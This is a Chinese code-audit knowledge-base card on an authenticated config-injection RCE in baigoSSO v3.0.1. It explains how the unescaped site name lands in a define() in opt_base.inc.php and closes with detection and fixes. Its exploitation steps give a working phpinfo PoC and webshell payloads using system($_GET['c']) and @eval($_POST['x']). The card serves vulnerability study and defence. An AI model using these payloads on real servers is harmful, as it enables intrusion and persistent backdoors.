---
id: web-php-rce-baigosso-backend-site-name-config-const-injection
title: baigoSSO v3.0.1 后台基本设置：站点名称未转义直接拼进 opt_base.inc.php 的 define 单引号常量，闭合单引号注入 phpinfo/webshell
type: scenario
domain: web
path: web/php/rce
technique: baigosso-config-const-single-quote-injection
tags:
- php
- sso
- cms
- backend
- config-injection
- define
- webshell
- rce
- code-audit
cve: []
severity: high
confidence: high
status: verified
affected_versions: baigoSSO v3.0.1
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1345
  verified_at: '2026-12-17T04:43:03+08:00'
  notes: 已对照原文全文与4张图核对：原文开头明确写'版本：v3.0.1'（产品版本声明，非仅测试环境），故 affected_versions=baigoSSO v3.0.1 保留成立。mdl_const/file_put 源码、站点名称 payload aaaaa');phpinfo();/*111111111、opt_base.inc.php 注入前后内容（BG_SITE_NAME/BG_SITE_DOMAIN/BG_SITE_SSIN j1Sszm）、刷新后 phpinfo（PHP 5.6.33，MAMP/Apache 2.0 Handler，URL /console/index.php?m=opt&a=base）均与原文及图 01-04 一致；phpinfo 的 5.6.33 与图 01 页脚 baigo SSO 3.0 只是复现环境信息，未写入 affected_versions。无 CVE，cve 留空正确。dedup 仅命中自身，其余候选为 related/new（不同产品不同 sink），dup-scan 无涉及本卡片对；无 sources/URL/文章ID/比赛名（PoC 中 localhost 配置 URL 为原文配置值）。
url: /docs/web/php/rce/web-php-rce-baigosso-backend-site-name-config-const-injection/
draft: false
kb_aliases:
- baigoSSO 后台 RCE
- baigoSSO 3.0.1 代码执行
- BG_SITE_NAME 注入
- opt_base.inc.php 注入
- mdl_const 配置写入
- baigoSSO getshell
---

## 一句话结论

开源单点登录系统 baigoSSO v3.0.1 的后台「系统设置 → 基本设置」保存时，配置生成函数 `mdl_const('base')` 把站点名称 `BG_SITE_NAME` 等字段直接拼进 `define('BG_SITE_NAME', '<值>');` 的单引号字符串中且未转义单引号；提交 `aaaaa');phpinfo();/*111111111` 即可闭合单引号与 `define(...)`，把 PHP 代码写进 `opt_base.inc.php`，刷新任意加载配置的页面即执行，后台管理员可由此获得 RCE。

## 原理

- **入口**：后台 `系统设置 → 基本设置`（`/console/index.php?m=opt&a=base`）保存表单后进入配置生成逻辑：先 `if (!fn_token('chk')) return array('rcode' => 'x030206');` 校验表单令牌，然后调用 `mdl_const('base')` 把基本设置常量写入配置文件。
- **不安全的拼接**（`mdl_const`）：
  ```php
  $_str_content = '<?php' . PHP_EOL;
  foreach ($this->arr_const[$str_type] as $_key=>$_value) {
      if (is_numeric($_value)) {
          $_str_content .= 'define(\'' . $_key . '\', ' . $_value . ');' . PHP_EOL;
      } else {
          $_str_content .= 'define(\'' . $_key . '\', \'' . rtrim(str_ireplace(PHP_EOL, '|', $_value), '/\\') . '\');' . PHP_EOL;
      }
  }
  if ($str_type == 'base') { $_str_content .= 'define(\'BG_SITE_SSIN\', \'' . fn_rand(6) . '\');' . PHP_EOL; }
  $_str_content = str_ireplace('||', '', $_str_content);
  $_num_size = $this->obj_file->file_put(BG_PATH_CONFIG . 'opt_' . $str_type . '.inc.php', $_str_content);
  ```
  字符串型配置只做了 `str_ireplace(PHP_EOL, '|', $_value)`（把换行换成 `|` 以保持一行）、`rtrim(..., '/\\')` 与全局的 `str_ireplace('||', '', ...)`（去掉 `||`），**没有 addslashes/var_export 等任何引号转义**——配置值被原样放进单引号字面量。
- **写文件**：`file_put($str_path, $str_content)` 即 `dir_mk($str_path)` 后 `file_put_contents($str_path, $str_content)`，目标为 `BG_PATH_CONFIG . 'opt_base.inc.php'`（基本设置）。
- **闭合注入**：站点名称填写 `aaaaa');phpinfo();/*111111111`，生成的 `opt_base.inc.php` 变成：
  ```php
  define('BG_SITE_NAME', 'aaaaa');phpinfo();/*111111111');
  ```
  `'` 闭合字符串、`);` 闭合 `define(...)`，`phpinfo();` 成为独立语句，末尾 `/*` 把原代码残余的 `111111111');` 注释掉，语法仍合法。
- **为什么执行**：`opt_base.inc.php` 是全局配置文件，被后台/前台页面 include；保存后刷新页面（原文截图 URL 为 `/console/index.php?m=opt&a=base`）配置被加载，注入代码立即执行（原文 phpinfo 显示 PHP 5.6.33，MAMP / macOS 环境）。
- **限制**：`is_numeric()` 为真的数值型字段走另一分支不能注入；换行会被替换为 `|` 并去掉 `||`，因此不能靠换行断开语句，单引号闭合即可；表单需要有效的 `fn_token` 令牌（正常登录后台打开页面提交即可带上）。

## 触发条件

- 目标为 baigoSSO v3.0.1（原文下载自 baigoStudio/baigoSSO 仓库并标明版本 v3.0.1）；
- 攻击者拥有后台管理员会话并能提交「系统设置 → 基本设置」表单（含有效表单令牌）；
- 配置目录可写，PHP 进程可写 `opt_base.inc.php`；
- 配置文件被页面 include，且 `phpinfo`/`system` 等函数未被禁用。

## 利用步骤

1. 登录 baigoSSO 后台，进入 `系统设置 → 基本设置`（`/console/index.php?m=opt&a=base`）。
2. 在「站点名称」输入框填 `aaaaa');phpinfo();/*111111111`（其余必填项保持正常），提交保存。
3. 确认写入：`opt_base.inc.php` 的 `BG_SITE_NAME` 行变为 `define('BG_SITE_NAME', 'aaaaa');phpinfo();/*111111111');`（原文截图 03→04）。
4. 刷新 `m=opt&a=base` 页面（或任意加载 `opt_base.inc.php` 的页面），页面输出 phpinfo（原文 PHP Version 5.6.33）即代码已执行。
5. 换成 `aaaaa');system($_GET['c']);/*` 或 `aaaaa');@eval($_POST['x']);/*` 等即可得到命令执行/webshell。

## PoC

站点名称输入：

```text
aaaaa');phpinfo();/*111111111
```

生成的 `opt_base.inc.php` 关键行：

```php
<?php
define('BG_SITE_NAME', 'aaaaa');phpinfo();/*111111111');
define('BG_SITE_DOMAIN', 'http://localhost:8888/baigoSSO-master');
define('BG_SITE_URL', 'http://127.0.0.1:8888/baigoSSO-master');
...
define('BG_SITE_SSIN', 'j1Sszm');
```

## 变体与关联

- 同模式（后台配置值未转义写进 PHP 文件）：
  - `web-php-rce-nzcms-wxpay-config-const-injection-webshell`（NZCMS 微信配置常量注入，`addslashes` 漏掉 COMPANY）
  - `web-php-rce-74cms-site-domain-config-var-export-injection`（74CMS `var_export+stripslashes` 配置注入）
  - `web-php-rce-hsycms-install-write-config-dbname-prefix-injection` / `web-php-rce-install-config-unescaped-dbname` 等安装/配置写入注入
- 变体：其他字符串型基本设置项（域名、首页 URL、日期格式等）同样进入 `define` 拼接，可同样尝试闭合注入；数值型字段（每页显示数等）不可用。
- 变体：payload 可用 `');?>...<?php /*` 结构或 `');phpinfo();//`（`//` 注释掉行尾），视剩余字符调整注释方式。

## 检测与防御

- 检测：后台配置表单出现 `'`、`)`、`/*`、`;` 等注入特征；`opt_base.inc.php`（配置目录下 `opt_*.inc.php`）被修改或出现异常 PHP 代码；Web 访问后出现 phpinfo/异常函数调用。
- 防御：写配置文件时对值使用 `var_export()` 或 `addslashes()` 并做严格白名单/格式校验（如 URL/日期格式）；配置目录移出 Web 可写范围或设只读；升级到修复版本；后台最小权限与操作审计。
